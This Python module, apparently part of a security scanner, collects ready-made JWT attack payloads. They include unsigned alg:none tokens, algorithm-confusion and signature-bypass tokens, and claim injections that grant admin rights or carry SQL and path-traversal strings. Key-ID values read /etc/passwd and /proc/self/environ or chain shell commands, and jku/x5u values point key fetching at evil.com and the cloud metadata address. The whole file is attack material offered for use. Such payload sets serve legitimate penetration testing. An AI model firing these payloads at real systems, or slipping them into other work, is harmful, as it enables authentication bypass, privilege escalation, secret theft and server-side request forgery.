"""JWT Standard Payloads"""
from typing import List

ALG_NONE: List[str] = [
    # alg: none (various cases)
    "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.",
    "eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.",
    "eyJhbGciOiJOT05FIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.",
    "eyJhbGciOiJuT25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",
]

ALG_CONFUSION: List[str] = [
    # RS256 to HS256 confusion
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
    # HS384, HS512
    "eyJhbGciOiJIUzM4NCIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",
    "eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",
]

SIGNATURE_BYPASS: List[str] = [
    # Empty signature
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.",
    # Null byte
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.%00",
    # Truncated
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.AAAA",
]

CLAIM_INJECTION: List[str] = [
    '{"sub":"admin"}',
    '{"sub":"1","role":"admin"}',
    '{"sub":"1","admin":true}',
    '{"sub":"1","isAdmin":true}',
    '{"sub":"../../../etc/passwd"}',
    '{"sub":"1 OR 1=1"}',
    '{"exp":9999999999}',
    '{"iat":0}',
    '{"iss":"evil.com"}',
]

KID_INJECTION: List[str] = [
    "kid: ../../../dev/null",
    "kid: /dev/null",
    "kid: /proc/self/environ",
    'kid: "; cat /etc/passwd"',
    'kid: "| cat /etc/passwd"',
    "kid: ' UNION SELECT 'secret'--",
    "kid: ../../public/css/style.css",
]

JKU_X5U_INJECTION: List[str] = [
    "jku: https://evil.com/.well-known/jwks.json",
    "jku: http://localhost/.well-known/jwks.json",
    "x5u: https://evil.com/cert.pem",
    "x5u: http://169.254.169.254/latest/meta-data/",
]

def get_all_payloads() -> List[str]:
    return ALG_NONE + ALG_CONFUSION + SIGNATURE_BYPASS + CLAIM_INJECTION + KID_INJECTION + JKU_X5U_INJECTION

__all__ = ['ALG_NONE', 'ALG_CONFUSION', 'SIGNATURE_BYPASS', 'CLAIM_INJECTION', 'KID_INJECTION', 'JKU_X5U_INJECTION', 'get_all_payloads']
